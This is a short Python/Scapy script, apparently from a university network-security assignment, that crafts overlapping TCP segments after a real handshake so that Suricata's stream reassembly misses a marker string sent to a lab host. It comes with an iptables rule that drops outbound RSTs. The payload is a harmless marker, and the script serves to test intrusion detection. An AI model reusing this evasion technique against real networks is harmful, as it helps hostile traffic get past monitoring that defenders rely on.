#!/usr/bin/env python3
"""Technique 2 - TCP segment overlap / stream reassembly (MACSH6011 Assignment 2).

Completes a genuine three-way handshake so the sensor tracks the connection as
established, then sends a benign segment followed by an overlapping segment
carrying the NETSEC-T2 marker in the same sequence range, then a FIN. Suricata
reassembles favour-old, so the marker is absent from the reconstructed stream.

Requires an egress iptables rule dropping outbound RSTs to the victim so the
userspace-crafted stream is not torn down by the kernel:
    sudo iptables -A OUTPUT -p tcp --tcp-flags RST RST -d 10.0.0.100 -j DROP

Authorised lab use only - target is the controlled testbed victim 10.0.0.100.
"""
from scapy.all import *
import random, time

victim, dport = "10.0.0.100", 80
sport = random.randint(1025, 65000)
ipl = IP(dst=victim)
seq0 = random.randint(1000, 1000000)
sa = sr1(ipl/TCP(sport=sport, dport=dport, flags="S", seq=seq0), timeout=3, verbose=0)
if not sa or not sa.haslayer(TCP) or not (sa[TCP].flags & 0x12):
    print("no SYN-ACK - aborting"); exit()
myseq, ackno = seq0 + 1, sa[TCP].seq + 1
send(ipl/TCP(sport=sport, dport=dport, flags="A", seq=myseq, ack=ackno), verbose=0)
time.sleep(0.3)
base = myseq
send(ipl/TCP(sport=sport, dport=dport, flags="PA", seq=base,    ack=ackno)/Raw(b"A"*24), verbose=0)                 # OLD benign
time.sleep(0.2)
send(ipl/TCP(sport=sport, dport=dport, flags="PA", seq=base+8,  ack=ackno)/Raw(b"NETSEC-T2" + b"A"*15), verbose=0)  # NEW marker, overlaps
time.sleep(0.3)
send(ipl/TCP(sport=sport, dport=dport, flags="FA", seq=base+32, ack=ackno), verbose=0)
print(f"sent TCP overlap on sport={sport}")
